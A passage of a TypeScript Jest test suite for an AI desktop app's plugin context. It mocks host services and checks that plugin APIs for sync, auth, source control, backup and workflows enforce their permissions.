/** @jest-environment jsdom */
const mockEgressTaint = jest.fn(async (..._args: unknown[]) => ({
  verified: true,
  marks: [] as unknown[],
}))
const mockRunPluginAgentTurn = jest.fn<Promise<unknown>, unknown[]>()
jest.mock("../api/agent-turn", () => {
  const actual = jest.requireActual("../api/agent-turn")
  return {
    ...actual,
    runPluginAgentTurn: (...args: unknown[]) =>
      mockRunPluginAgentTurn.getMockImplementation()
        ? mockRunPluginAgentTurn(...args)
        : actual.runPluginAgentTurn(...args),
  }
})
jest.mock("@/lib/execution/personal-sink", () => ({
  ...jest.requireActual("@/lib/execution/personal-sink"),
  readRunPersonalTaint: (...args: unknown[]) => mockEgressTaint(...args),
}))
/**
 * Plugin Context Tests
 */

import { preloadModulePluginApis } from "@/lib/plugin/core/module-plugin-api"
import {
  __resetLiteralCredentialWarningsForTesting,
  createGuardedBrowserAPI,
  createPluginContext,
  createFullPluginContext,
  isFullPluginContext,
} from "./context"
import type {
  Plugin,
  PluginManifest,
  PluginPermission,
} from "@cognia/plugin-contract/types/plugin/index"
import type { PluginManager } from "./manager"
import { generateCodeVerifier } from "@cognia/provider-core/providers/oauth"
import { invoke } from "@tauri-apps/api/core"
import { getExecutor } from "@/lib/workflow/nodes/registry"

jest.mock("@cognia/provider-core/providers/oauth", () => {
  const actual = jest.requireActual("@cognia/provider-core/providers/oauth")
  return { ...actual, generateCodeVerifier: jest.fn(actual.generateCodeVerifier) }
})
import { isTauri } from "@/lib/native/utils"
import { getPermissionGuard, resetPermissionGuard, PermissionError } from "@/lib/plugin/security"
import { executeAgent } from "@/lib/ai/agent/agent-executor"
import { getExternalAgentManager } from "@/lib/ai/agent/external/manager"
import { createAgentFromPreset } from "@/lib/ai/agent/external/config/presets"
import {
  protocolAdapterRegistry,
  unregisterPluginProtocolAdaptersByPlugin,
  __resetPluginProtocolAdaptersForTesting,
} from "@/lib/ai/agent/external/protocol-adapter"
import {
  HOST_BACKGROUND,
  pluginExecutionContext,
  withPluginExecutionContext,
  withPluginContentDispatch,
} from "./invocation-identity"
import { invokePluginTool } from "@/lib/plugin/core/invoke-plugin-tool"
import {
  __resetPluginHostRuntimesForTesting,
  setAmbientHostRuntime,
} from "@/lib/plugin/runtime/host-runtime"
import { usePluginModalStore } from "@/stores/plugin-runtime/plugin-modal-store"
import {
  initializePluginPermissions,
  revokePluginPermissions,
} from "@/lib/plugin/api/permission-api"
import { __resetBackgroundAgentManagerForTesting } from "@/lib/ai/agent/background-agent-manager"
import { nodeCatalogEntry, __resetPluginCatalogForTesting } from "@/lib/workflow/nodes/catalog"
import { schedulerDb } from "@/lib/scheduler/scheduler-db"
import { getTaskScheduler } from "@/lib/scheduler/task-scheduler"
import { SchedulerError } from "@/lib/scheduler/errors"
import type { ScheduledTask, TaskExecution } from "@/types/scheduler"
import {
  __resetCharacterPacksForTesting,
  getPackWarnings,
  registerCharacterPack,
} from "@/lib/plugin/registries/character-pack-registry"
import { __resetSkillsForTesting } from "@/lib/plugin/registries/skill-registry"
import { __resetMcpServerPresetsForTesting } from "@/lib/plugin/registries/mcp-server-preset-registry"
import { __resetNativeAnthropicToolsForTesting } from "@/lib/plugin/registries/native-anthropic-tool-registry"
import { PluginDisposableScope } from "./disposable-scope"
import { PluginRegistry } from "./registry"
import {
  getPluginApiMethodContract,
  subscribePluginApiAudit,
  pluginApiRuntimeForType,
} from "../contracts/interface-catalog"
import { PLUGIN_API_NAMESPACE_CONTRACTS } from "@cognia/plugin-sdk/contracts"
import { routePythonHostRequest } from "@/lib/plugin/python/host-request-router"
import { clearAllLinkMatchers, getLinkMatcher } from "@/lib/plugin/api/link-matchers"
import {
  registerViewContainer,
  __resetViewContainersForTesting,
} from "@/lib/plugin/registries/view-container-registry"
import { useUIStore } from "@/stores/ui"
import { getPluginConsentBroker } from "../security/consent-broker"
import {
  clearPermissionRequests,
  resolvePluginPermission,
  subscribePermissionRequests,
} from "../security/permission-requests"
import { createElement } from "react"
import { createWorkflowAuthorAPI } from "../api/workflow-author-api"
import { fireEvent, render, screen } from "@testing-library/react"
import { Dialog, DialogContent } from "@/components/ui/dialog"
import * as pluginPiiGate from "@/lib/plugin/api/plugin-pii-gate"
import { getSecret } from "@/lib/keyring"
import {
  __resetPluginConfigReferencesForTesting,
  __setPluginConfigReferenceBackendsForTesting,
  refreshPluginConfigEnvironment,
} from "./config-references"
import {
  __resetPluginUserOverridesForTesting,
  __setPluginUserOverridesForTesting,
} from "./plugin-user-overrides"
import { endPluginAgentSession, resumePluginAgentSession } from "@/lib/plugin/agent-sdk/session"
import type { PluginAgentAPI } from "@cognia/plugin-contract/types/plugin/plugin"
jest.mock("@/lib/plugin/agent-sdk/session", () => {
  const actual = jest.requireActual("@/lib/plugin/agent-sdk/session")
  return {
    ...actual,
    resumePluginAgentSession: jest.fn(actual.resumePluginAgentSession),
    endPluginAgentSession: jest.fn(actual.endPluginAgentSession),
  }
})
import { readSharedMemory, queryTwinMemory } from "@/lib/plugin/agent-sdk/context-providers"
jest.mock("@/lib/plugin/agent-sdk/context-providers", () => ({
  ...jest.requireActual("@/lib/plugin/agent-sdk/context-providers"),
  readSharedMemory: jest.fn(async () => []),
  queryTwinMemory: jest.fn(async () => []),
}))

// createPkceFlow records a single-use Host auth attempt (ADR-0246 §6). Its
// replay receipt normally lives in Dexie; keep it in memory for this suite.
jest.mock("@/lib/plugin/auth/auth-attempts", () => {
  const actual = jest.requireActual("@/lib/plugin/auth/auth-attempts")
  const rows = new Map<string, { state: string; expiresAt: number }>()
  const { HostAuthSecrets } = jest.requireActual("@/lib/plugin/auth/connection-credentials")
  // jsdom has neither navigator.locks nor IndexedDB; the suite is single-context.
  const lock = (_name: string, task: (assertHeld: () => void) => Promise<unknown>) => task(() => {})
  const store = new actual.AuthAttemptStore(
    new HostAuthSecrets("auth-attempts", { native: false, lock }),
    {
      get: async (state: string) => rows.get(state),
      put: async (row: { state: string; expiresAt: number }) => rows.set(row.state, row),
      expired: async (now: number) => [...rows.values()].filter((row) => row.expiresAt <= now),
      delete: async (state: string) => rows.delete(state),
    },
    Date.now,
    lock
  )
  return {
    ...actual,
    getAuthAttemptStore: () => store,
    createAttempt: (input: unknown) => store.createAttempt(input),
    consumeAttempt: (state: string, binding: unknown) => store.consumeAttempt(state, binding),
    cancelAttempt: (state: string) => store.cancelAttempt(state),
  }
})
import { secretRef } from "@cognia/plugin-sdk"
import {
  __resetAuthRegistryForTesting,
  __makeSession,
  getSession as getRegistrySession,
} from "@/lib/plugin/auth/auth-provider-registry"

jest.mock("../api/workflow-author-api", () => {
  const actual = jest.requireActual("../api/workflow-author-api")
  return { ...actual, createWorkflowAuthorAPI: jest.fn(actual.createWorkflowAuthorAPI) }
})

// Keep the real sanitizer while exposing a mutable call-through spy seam.
// The launcher runs a caller engine at once; its row writes are its own suite's.
const mockLaunchChildRun = jest.fn(
  async (input: {
    childId: string
    target: { engine: { run: (signal: AbortSignal) => Promise<unknown> } }
  }) => ({
    started: true,
    childId: "c",
    executionRunId: "execution:job:c",
    outcome: input.target.engine
      .run(new AbortController().signal)
      .catch((error: unknown) => ({ status: "failed", error: String(error) })),
  })
)
jest.mock("@/lib/execution/launch-child-run", () => ({
  launchChildRun: (input: never) => mockLaunchChildRun(input),
}))
jest.mock("@/lib/plugin/api/plugin-pii-gate", () => ({
  __esModule: true,
  ...jest.requireActual("@/lib/plugin/api/plugin-pii-gate"),
}))

jest.mock("@/lib/keyring", () => ({
  ...jest.requireActual("@/lib/keyring"),
  getSecret: jest.fn(),
}))

// Mock Tauri invoke
jest.mock("@tauri-apps/api/core", () => ({
  invoke: jest.fn().mockResolvedValue(null),
}))
jest.mock("@/lib/tauri/transport-instance", () => ({
  transport: {
    call: (...args: unknown[]) => jest.requireMock("@tauri-apps/api/core").invoke(...args),
  },
}))

// Mock the logger so it routes to console for test assertions
jest.mock("./logger", () => ({
  loggers: {
    ipc: { warn: jest.fn() },
    manager: { info: jest.fn(), warn: jest.fn(), error: jest.fn(), debug: jest.fn() },
    registry: { info: jest.fn(), warn: jest.fn(), error: jest.fn(), debug: jest.fn() },
  },
  createPluginSystemLogger: jest.fn(() => {
    const base = {
      info: (...args: unknown[]) => console.info(...args),
      warn: (...args: unknown[]) => console.warn(...args),
      error: (...args: unknown[]) => console.error(...args),
      debug: (...args: unknown[]) => console.debug(...args),
      // The real wrapper returns a logger carrying the context. Record it so a
      // test can read back what the plugin logger was tagged with.
      withContext: (context: Record<string, unknown>) => ({ ...base, context }),
    }
    return base
  }),
}))

// Mock rate limiter
const mockRateLimitCheck = jest.fn<void, [pluginId: string, operation: string]>()
jest.mock("@/lib/plugin/security/rate-limiter", () => ({
  getPluginRateLimiter: () => ({
    check: (pluginId: string, operation: string) => mockRateLimitCheck(pluginId, operation),
    checkLimit: jest.fn().mockReturnValue(true),
  }),
}))

jest.mock("@/lib/native/utils", () => ({
  isTauri: jest.fn(() => false),
}))

let mockHomeEpoch = 0
const mockHomeActive = jest.fn(() => true)
jest.mock("@/lib/scheduler/scheduler-db", () => ({
  schedulerDb: {
    pinned() {
      const epoch = mockHomeEpoch
      return { ...this, isActive: () => epoch === mockHomeEpoch && mockHomeActive() }
    },
    readTaskHistory: jest.fn((read: () => Promise<unknown>) => read()),
    getTask: jest.fn(),
    getFilteredTasks: jest.fn().mockResolvedValue([]),
    getExecution: jest.fn(),
    getTaskExecutions: jest.fn().mockResolvedValue([]),
    createExecution: jest.fn().mockResolvedValue(undefined),
    updateExecution: jest.fn().mockResolvedValue(undefined),
  },
}))

const mockUnsubscribeExecutions = jest.fn()
const mockSubscribeToTaskExecutions = jest.fn(
  (_listener: (event: { task: ScheduledTask; execution: TaskExecution }) => void) =>
    mockUnsubscribeExecutions
)
jest.mock("@/lib/scheduler/task-scheduler", () => ({
  getTaskScheduler: jest.fn(),
  subscribeToTaskExecutions: (
    listener: (event: { task: ScheduledTask; execution: TaskExecution }) => void
  ) => mockSubscribeToTaskExecutions(listener),
}))

// The write gate has its own suite; here it is a spy, so `createTask` can be
// shown to ask it, and to stop when it refuses.
const mockAssertTaskWriteAllowed = jest.fn(async (_request: unknown) => undefined as void)
jest.mock("@/lib/scheduler/write-authority", () => ({
  assertTaskWriteAllowed: (request: unknown) => mockAssertTaskWriteAllowed(request),
}))

const mockCancelPluginTaskExecution = jest.fn(
  (_id: string, _owner?: { taskId: string; pluginId: string; runRevision?: string | null }) => false
)
jest.mock("@/lib/scheduler/executors/plugin-executor", () => ({
  cancelPluginTaskExecution: (
    id: string,
    owner?: { taskId: string; pluginId: string; runRevision?: string | null }
  ) => mockCancelPluginTaskExecution(id, owner),
}))

// Sonner toast — `ui.showToast` routes here.
jest.mock("sonner", () => ({
  toast: Object.assign(jest.fn(), {
    info: jest.fn(),
    success: jest.fn(),
    warning: jest.fn(),
    error: jest.fn(),
  }),
}))

jest.mock("../contracts/diagnostics-store", () => ({
  recordSilentFailure: jest.fn(),
  recordPluginPointDiagnostic: jest.fn(),
  getPluginPointDiagnostics: jest.fn(() => []),
  getAllPluginPointDiagnostics: jest.fn(() => ({})),
  clearPluginPointDiagnostics: jest.fn(),
  clearAllPluginPointDiagnostics: jest.fn(),
  subscribePluginPointDiagnostics: jest.fn(() => () => {}),
  getPluginPointDiagnosticsRevision: jest.fn(() => 0),
}))

const dispatchPluginTrigger = jest.fn(async (_input: unknown) => ({
  accepted: true,
  runId: "run-1",
  duplicate: false,
}))
jest.mock("../bridge/plugin-trigger-dispatch", () => ({
  dispatchPluginTrigger: (input: unknown) => dispatchPluginTrigger(input),
}))

// Mock IPC, message-bus, i18n-loader, debugger
jest.mock("../messaging/ipc", () => ({
  createIPCAPI: jest.fn(() => ({})),
}))
jest.mock("../messaging/message-bus", () => ({
  createEventAPI: jest.fn(() => ({})),
}))
jest.mock("../utils/i18n-loader", () => ({
  getPluginI18nLoader: jest.fn(() => ({
    createPluginAPI: jest.fn(() => ({})),
  })),
}))
const mockStartDebugSession = jest.fn()
const mockCreateDebugContext = jest.fn((_pluginId: string, context: unknown) => context)
jest.mock("../devtools/debugger", () => ({
  getPluginDebugger: jest.fn(() => ({
    startSession: mockStartDebugSession,
    createDebugContext: mockCreateDebugContext,
  })),
}))

// Mock plugin store
const mockStorePlugins: Record<string, { config?: Record<string, unknown> }> = {}
jest.mock("@/stores/plugin-runtime", () => ({
  usePluginStore: {
    getState: () => ({
      plugins: mockStorePlugins,
      emitEvent: jest.fn(),
      registerPluginTool: jest.fn(),
      unregisterPluginTool: jest.fn(),
      registerPluginMode: jest.fn(),
      unregisterPluginMode: jest.fn(),
      registerPluginComponent: jest.fn(),
    }),
  },
}))

// Mock a2ui store. One shared object rather than a fresh one per `getState()`
// so a test can assert on what the API actually dispatched.
const a2uiStoreState = {
  createSurface: jest.fn(),
  deleteSurface: jest.fn(),
  updateComponents: jest.fn(),
  updateDataModel: jest.fn(),
  getSurface: jest.fn(),
  processMessage: jest.fn(),
}
jest.mock("@/stores/a2ui", () => ({
  useA2UIStore: { getState: () => a2uiStoreState },
}))

// Mock settings store
jest.mock("@/stores/settings", () => ({
  useSettingsStore: {
    getState: () => ({}),
    subscribe: jest.fn(() => () => {}),
  },
}))

// Mock the imperative agent-execution entry points (dynamically imported by
// `createAgentAPI`). The background-agent-manager + permission-api stay REAL
// so cancellation registration and permission gating are exercised end-to-end.
jest.mock("@/lib/ai/agent/agent-executor", () => {
  // The execution service dispatches through the rail functions, not
  // `executeAgent` directly. Both rails delegate to the one mock so every
  // assertion below still reads the config the service actually built.
  const executeAgent = jest.fn(async () => ({
    text: "agent reply",
    channel: "text",
    toolsAvailable: false,
  }))
  return {
    executeAgent,
    runAgentRail: (...a: unknown[]) => executeAgent(...(a as [])),
    runCompletionRail: (...a: unknown[]) => executeAgent(...(a as [])),
  }
})
jest.mock("@/lib/plugin/core/invoke-plugin-tool", () => ({
  invokePluginTool: jest.fn(async (pluginId: string, toolName: string) => ({
    result: { ok: true, toolName },
    pluginId,
    toolName,
  })),
}))
jest.mock("@/lib/ai/agent/external/manager", () => ({
  getExternalAgentManager: jest.fn(),
}))
jest.mock("@/lib/ai/agent/external/config/presets", () => ({
  registerPreset: jest.fn(),
  createAgentFromPreset: jest.fn(),
}))
// `runExternalAgent` admission reads the master switch / the target config
// from the store and the readiness verdict from the lifecycle (ADR-0216).
const mockExternalAgentStoreState = {
  enabled: true,
  defaultPermissionMode: "default",
  getAgent: jest.fn((_id: string): unknown => undefined),
}
jest.mock("@/stores/agent/external-agent-store", () => ({
  useExternalAgentStore: {
    getState: () => mockExternalAgentStoreState,
    subscribe: () => () => {},
  },
}))
const mockExternalAgentLifecycle = {
  assessReadiness: jest.fn(async () => ({ status: "ready" })),
  connect: jest.fn(async () => undefined),
}
jest.mock("@/lib/ai/agent/external/lifecycle/service", () => ({
  getExternalAgentLifecycleService: async () => mockExternalAgentLifecycle,
}))

const mockManifest: PluginManifest = {
  id: "test-plugin",
  name: "Test Plugin",
  version: "1.0.0",
  description: "A test plugin",
  type: "frontend",
  capabilities: ["tools"],
  author: { name: "Test" },
  main: "index.ts",
  permissions: ["network:fetch", "network:upload"],
  networkAccess: {
    allowedDomains: ["*"],
    reasoning: "Test fixture: exercises the unrestricted-egress opt-in.",
  },
}

const createMockPlugin = (overrides?: Partial<Plugin>): Plugin => ({
  manifest: mockManifest,
  status: "enabled",
  source: "local",
  path: "/plugins/test-plugin",
  config: {},
  ...overrides,
})

const mockManager = {
  // The promoted `web_fetch` reads the caller's manifest to apply the same
  // `networkAccess` egress clamp `ctx.network` gets, so the stub has to answer.
  getPlugin: jest.fn(() => createMockPlugin()),
  getPluginPointGovernanceMode: jest.fn(() => "warn"),
  createPluginServicesAPI: jest.fn(() => ({
    isAvailable: () => false,
    getProvider: () => undefined,
  })),
  callPythonFunction: jest.fn(),
  evalPython: jest.fn(),
  importPythonModule: jest.fn(),
  importLibraryModule: jest.fn(),
  callPythonModule: jest.fn(),
  getPythonModuleAttribute: jest.fn(),
} as unknown as PluginManager

const mockIsTauri = isTauri as jest.MockedFunction<typeof isTauri>
const mockSchedulerDb = schedulerDb as jest.Mocked<typeof schedulerDb>
const mockGetTaskScheduler = getTaskScheduler as jest.MockedFunction<typeof getTaskScheduler>

function pluginTask(overrides: Partial<ScheduledTask> = {}): ScheduledTask {
  const now = new Date("2026-07-16T00:00:00.000Z")
  return {
    id: "plugin-task-1",
    name: "Plugin task",
    type: "plugin",
    trigger: { type: "interval", intervalMs: 60_000 },
    payload: { pluginId: "test-plugin", handler: "heartbeat", args: {} },
    config: {
      timeout: 300_000,
      maxRetries: 0,
      retryDelay: 60_000,
      runMissedOnStartup: false,
      allowConcurrent: false,
    },
    notification: { onStart: false, onComplete: false, onError: true },
    status: "active",
    runCount: 0,
    successCount: 0,
    failureCount: 0,
    createdAt: now,
    updatedAt: now,
    ...overrides,
  }
}

// `ctx.a2ui` and `ctx.connectors` are built by their modules, whose plugin
// API the manager loads before it builds a context.
beforeAll(() => preloadModulePluginApis())

describe("createPluginContext", () => {
  it("does not infer a proposal grant from a bundled ID or workflow read access", () => {
    const id = "cognia-workflow-ai"
    getPermissionGuard().registerPlugin(id, ["workflow:read"])
    const context = createFullPluginContext(
      createMockPlugin({ source: "builtin", manifest: { ...mockManifest, id } }),
      mockManager
    )
    expect(() => context.workflow.stageProposal({} as never)).toThrow(/canvas:write/)
  })
  it("constructs the plugin API without loading dialog or chat renderers", () => {
    createPluginContext(createMockPlugin(), mockManager)
    for (const renderer of [
      "@/components/plugins/dialogs/plugin-data-dialog",
      "@/components/artifacts/artifact-preview",
      "@/components/context-workbench/resource-workbench-chat-panel",
      "@/hooks/chat/use-agent-chat-controller",
    ]) {
      expect(require.cache[require.resolve(renderer)] !== undefined).toBe(false)
    }
  })

  beforeEach(() => {
    mockStartDebugSession.mockClear()
    mockCreateDebugContext.mockClear()
    mockIsTauri.mockReturnValue(false)
    __resetCharacterPacksForTesting()
    __resetSkillsForTesting()
    __resetMcpServerPresetsForTesting()
    __resetNativeAnthropicToolsForTesting()
    // The native fs/clipboard/secrets/network namespaces are now guarded — a
    // call fails closed unless the plugin's permission is registered. Register
    // the superset the suite exercises so the existing call-site assertions
    // still reach their implementations.
    resetPermissionGuard()
    getPermissionGuard().registerPlugin("test-plugin", [
      "filesystem:read",
      "filesystem:write",
      "clipboard:read",
      "clipboard:write",
      "secrets:read",
      "secrets:write",
      "network:fetch",
      "database:read",
      "database:write",
    ])
    Object.defineProperty(global.navigator, "clipboard", {
      configurable: true,
      value: {
        readText: jest.fn().mockResolvedValue("browser clipboard"),
        writeText: jest.fn().mockResolvedValue(undefined),
      },
    })
  })

  it("should create context with plugin ID", () => {
    const plugin = createMockPlugin()
    const context = createPluginContext(plugin, mockManager)

    expect(context.pluginId).toBe("test-plugin")
  })

  it("mounts the public docs provider and sync namespaces with permission enforcement", () => {
    const ctx = createFullPluginContext(createMockPlugin(), mockManager)
    expect(typeof ctx.sync.register).toBe("function")
    expect(() =>
      ctx.sync.register("sample", {
        itemId: String,
        fetchPage: async () => ({ items: [], cursor: "cursor" }),
        applyPage: async () => {},
      })
    ).toThrow(/sync.register.*permission/)
    expect(typeof ctx.docsProviders.register).toBe("function")
    expect(() =>
      ctx.docsProviders.register({
        id: "docs",
        mentionPrefix: "test-plugin.docs:",
        kinds: ["doc"],
        listAccounts: async () => [],
        matchRef: () => null,
        fetch: jest.fn(),
      })
    ).toThrow(/docs:provide/)
  })

  it("mounts the delivery namespaces behind their permissions (ADR-0264 §7)", async () => {
    const ctx = createFullPluginContext(createMockPlugin(), mockManager)
    const refusal = async (call: () => unknown) => {
      try {
        await call()
      } catch (error) {
        return String(error)
      }
      return "allowed"
    }
    expect(await refusal(() => ctx.executionRoots.create({ key: "k", title: "t" }))).toMatch(
      /agent:control/
    )
    expect(await refusal(() => ctx.deliveryDecisions.list("root"))).toMatch(/agent:control/)
    expect(await refusal(() => ctx.changesets.get("cs1"))).toMatch(/git:read|agent:control/)
    expect(
      await refusal(() => ctx.issues.startRun("MERC-1", { engine: "agent-task", requestKey: "k" }))
    ).toMatch(/issue:write|agent:dispatch/)
  })

  it("mounts source control providers behind their permission", () => {
    const provider = {
      id: "depot",
      label: "Acme VCS",
      listRepositories: async () => [],
      readRepository: async () => ({ groups: [] }),
    }
    const denied = createFullPluginContext(createMockPlugin(), mockManager)
    expect(() => denied.sourceControl.registerProvider(provider)).toThrow(/scm:provide/)
    const manifest = { ...mockManifest, permissions: ["scm:provide" as const] }
    getPermissionGuard().registerPlugin(manifest.id, manifest.permissions)
    const allowed = createFullPluginContext(createMockPlugin({ manifest }), mockManager)
    const registration = allowed.sourceControl.registerProvider(provider)
    expect(registration.providerId).toBe(`${manifest.id}:depot`)
    registration.unregister()
  })

  it("mounts backup destination registration with manifest ownership and permissions", () => {
    const contribution = {
      id: "archive",
      label: "Archive",
      readiness: async () => ({ state: "ready" as const }),
      upload: jest.fn(),
    }
    const manifest = {
      ...mockManifest,
      permissions: ["backup:destination" as const],
      backupDestinations: [{ id: "archive", label: "Archive" }],
    }
    const plugin = createMockPlugin({ manifest })
    const denied = createFullPluginContext(plugin, mockManager)
    expect(() => denied.backup.registerDestination(contribution)).toThrow(/backup:destination/)
    getPermissionGuard().registerPlugin("test-plugin", ["backup:destination"])
    const ctx = createFullPluginContext(plugin, mockManager)
    const registration = ctx.backup.registerDestination(contribution)
    expect(registration.destinationId).toBe("plugin:test-plugin/archive")
    registration.unregister()
  })

  it("mounts issue-sync registration with issue:write enforcement", () => {
    const ctx = createFullPluginContext(createMockPlugin(), mockManager)
    expect(typeof ctx.issues.registerSyncProvider).toBe("function")
    expect(() => ctx.issues.registerSyncProvider({ id: "tracker" } as never)).toThrow(/issue:write/)
  })

  it("honors auth revocations and optional runtime grants on an existing context", async () => {
    const guard = getPermissionGuard()
    guard.registerPlugin("test-plugin", ["auth:consume", "auth:provide"])
    const ctx = createFullPluginContext(
      createMockPlugin({
        manifest: { ...mockManifest, permissions: ["auth:consume", "auth:provide"] },
      }),
      mockManager
    )
    const session = __makeSession({
      accessToken: "secret",
      account: { id: "u", label: "U" },
      scopes: [],
    })
    const dispose = ctx.auth.registerProvider({
      id: "context-auth",
      label: "Auth",
      getSessions: async () => [],
      createSession: async () => session,
      removeSession: async () => {},
    })
    try {
      const listener = jest.fn()
      ctx.auth.onDidChangeSessions(listener)
      await ctx.auth.getSession("context-auth", [], { createIfNone: true })
      expect(listener).toHaveBeenCalledTimes(1)
      guard.revoke("test-plugin", "auth:consume")
      await expect(
        Promise.resolve().then(() => ctx.auth.getSession("context-auth", []))
      ).rejects.toThrow(/auth:consume/)
      await expect(
        Promise.resolve().then(() => ctx.auth.getSessions("context-auth"))
      ).rejects.toThrow(/auth:consume/)
      expect(() => ctx.auth.onDidChangeSessions(jest.fn())).toThrow(/auth:consume/)
      await getRegistrySession("context-auth", [], { forceNewSession: true })
      expect(listener).toHaveBeenCalledTimes(1)
      guard.revoke("test-plugin", "auth:provide")
      expect(() =>
        ctx.auth.registerProvider({
          id: "denied",
          label: "Denied",
          getSessions: async () => [],
          createSession: async () => session,
          removeSession: async () => {},
        })
      ).toThrow(/auth:provide/)

      const optional = createFullPluginContext(
        createMockPlugin({
          manifest: {
            ...mockManifest,
            permissions: [],
            optionalPermissions: ["auth:consume", "auth:provide"],
          },
        }),
        mockManager
      )
      guard.grant("test-plugin", "auth:consume", { grantedBy: "user" })
      guard.grant("test-plugin", "auth:provide", { grantedBy: "user" })
      await optional.auth.getSession("context-auth", [], { forceNewSession: true })
      expect(listener).toHaveBeenCalledTimes(2)
      guard.revoke("test-plugin", "auth:consume")
      await getRegistrySession("context-auth", [], { forceNewSession: true })
      expect(listener).toHaveBeenCalledTimes(2)
    } finally {
      dispose()
      __resetAuthRegistryForTesting()
    }
  })

  it("tags ctx.logger as the plugin log source, debug session or not", () => {
    // `getLogSource()` in the log panel keys off `origin`/`runtime`, so an
    // untagged logger files a plugin's own output as ordinary frontend noise
    // and the detail pane's `src=plugin` deep link matches none of it. Tagging
    // it here rather than bridging the devtools ring is what makes that true
    // for a built-in plugin with developer mode off, which is the default.
    const context = createPluginContext(createMockPlugin(), mockManager)

    expect((context.logger as unknown as { context: Record<string, unknown> }).context).toEqual({
      runtime: "plugin",
      origin: "plugin",
      pluginId: "test-plugin",
    })
  })

  it("tags debug sessions with the activation generation", () => {
    const plugin = createMockPlugin()

    const context = createPluginContext(plugin, mockManager, {
      enableDebug: true,
      generation: 12,
    })

    expect(mockStartDebugSession).toHaveBeenCalledWith("test-plugin", 12)
    expect(mockCreateDebugContext).toHaveBeenCalledWith(
      "test-plugin",
      expect.objectContaining({ pluginId: "test-plugin" })
    )
    expect(context.pluginId).toBe("test-plugin")
  })

  it("refreshes character-pack dependency warnings after imperative registrations", () => {
    const context = createPluginContext(createMockPlugin(), mockManager)
    registerCharacterPack("waiting", {
      id: "waiting",
      name: "Waiting",
      version: "1.0.0",
      characters: [],
      requires: {
        skills: ["dynamic-skill"],
        mcpServerPresets: ["dynamic-mcp"],
        nativeAnthropicTools: ["dynamic-native-tool"],
      },
    })

    expect(getPackWarnings("waiting")).toHaveLength(3)

    context.agent.registerSkill({
      id: "dynamic-skill",
      name: "Dynamic skill",
      description: "Registers after the pack.",
      source: { kind: "inline", markdown: "# Dynamic skill" },
    })
    expect(getPackWarnings("waiting").map((warning) => warning.missingId)).toEqual([
      "dynamic-mcp",
      "dynamic-native-tool",
    ])

    context.agent.registerMcpServerPreset({
      id: "dynamic-mcp",
      name: "Dynamic MCP",
      transport: "stdio",
      config: { command: "echo" },
    })
    expect(getPackWarnings("waiting").map((warning) => warning.missingId)).toEqual([
      "dynamic-native-tool",
    ])

    context.agent.registerNativeAnthropicTool({
      id: "dynamic-native-tool",
      name: "Dynamic native tool",
      type: "bash_20250124",
      executeIpc: { invoke: "dynamic_native_tool" },
    })
    expect(getPackWarnings("waiting")).toEqual([])
  })

  describe("workflow extension API", () => {
    beforeEach(() => {
      dispatchPluginTrigger.mockClear()
    })

    afterEach(() => {
      __resetPluginCatalogForTesting()
    })

    it("binds the host workflow author API to its owning plugin", () => {
      createPluginContext(
        createMockPlugin({ manifest: { ...mockManifest, id: "workflow-owner" } }),
        mockManager
      )
      expect(createWorkflowAuthorAPI).toHaveBeenLastCalledWith("workflow-owner")
    })

    it("surfaces plugin node default params and binds execution to its exact workflow run", async () => {
      const fake = await import("fake-indexeddb")
      const { default: Dexie } = await import("dexie")
      Dexie.dependencies.indexedDB = fake.indexedDB
      Dexie.dependencies.IDBKeyRange = fake.IDBKeyRange
      Object.defineProperty(globalThis, "indexedDB", { configurable: true, value: fake.indexedDB })
      Object.defineProperty(globalThis, "IDBKeyRange", {
        configurable: true,
        value: fake.IDBKeyRange,
      })
      ;(await import("@/lib/db/schema")).__resetDbForTesting()
      const fixture = (await import("@/lib/db/test-fixture")).createDbTestFixture({ seeded: false })
      await fixture.initialize()
      await (
        await import("@/lib/execution/acting-authority")
      ).startToolExecutionRun("workflow-session", { runId: "execution:workflow:service-workflow" })
      try {
        const context = createPluginContext(createMockPlugin(), mockManager)
        const seen: unknown[] = []
        const dispose = context.workflow.registerNode({
          kind: "action.format",
          typeVersion: 1,
          category: "plugin",
          label: "Format",
          description: "Format text",
          iconName: "Wand",
          paramsSchema: { type: "object" },
          defaultParams: { mode: "markdown", retries: 2 },
          execute: async () => {
            await Promise.resolve()
            seen.push(pluginExecutionContext("test-plugin"))
            return { output: {} }
          },
        })

        const entry = nodeCatalogEntry("test-plugin.action.format" as never)
        expect(entry.defaultParams).toEqual({ mode: "markdown", retries: 2 })
        expect(entry.typeVersion).toBe(1)
        await getExecutor("test-plugin.action.format" as never, 1)!.execute({
          runId: "service-workflow",
        } as never)
        expect(seen).toEqual([
          {
            executionRunId: "execution:workflow:service-workflow",
            invocationId: expect.any(String),
          },
        ])
        expect(pluginExecutionContext("test-plugin")).toBeUndefined()

        dispose()
      } finally {
        await fixture.dispose()
      }
    })

    it("surfaces plugin trigger default params on the hot-merged catalog entry", () => {
      const context = createPluginContext(createMockPlugin(), mockManager)
      const dispose = context.workflow.registerTrigger({
        kind: "trigger.webhookLite",
        typeVersion: 1,
        label: "Webhook lite",
        description: "Receive webhook events",
        iconName: "Webhook",
        paramsSchema: { type: "object" },
        defaultParams: { path: "/demo", method: "POST" },
        start: async () => ({ stop: jest.fn() }),
      })

      const entry = nodeCatalogEntry("trigger.test-plugin.webhookLite" as never)
      expect(entry.defaultParams).toEqual({ path: "/demo", method: "POST" })
      expect(entry.typeVersion).toBe(1)

      dispose()
    })

    it("forwards an exact workflow trigger-node id for plugin emissions", async () => {
      const context = createPluginContext(createMockPlugin(), mockManager)

      await expect(
        context.workflow.emitTriggerEvent(
          "wf-1",
          "trigger.webhookLite",
          { event: "created" },
          "root-b",
          { eventId: "evt-1" }
        )
      ).resolves.toEqual({ accepted: true, runId: "run-1", duplicate: false })

      expect(dispatchPluginTrigger).toHaveBeenCalledWith({
        pluginId: "test-plugin",
        workflowId: "wf-1",
        kind: "trigger.webhookLite",
        payload: { event: "created" },
        triggerId: "root-b",
        eventId: "evt-1",
      })
    })
  })

  describe("scheduler API", () => {
    const engine = {
      createTask: jest.fn(),
      updateTask: jest.fn(),
      deleteTask: jest.fn(),
      pauseTask: jest.fn(),
      resumeTask: jest.fn(),
      runTaskNow: jest.fn(),
      cancelExecution: jest.fn(),
      getQueuedStartTarget: jest.fn(),
      fireEventTasks: jest.fn(),
    }

    beforeEach(() => {
      jest.clearAllMocks()
      mockGetTaskScheduler.mockReturnValue(engine as never)
      engine.getQueuedStartTarget.mockReturnValue(undefined)
      mockSchedulerDb.getTask.mockResolvedValue(null)
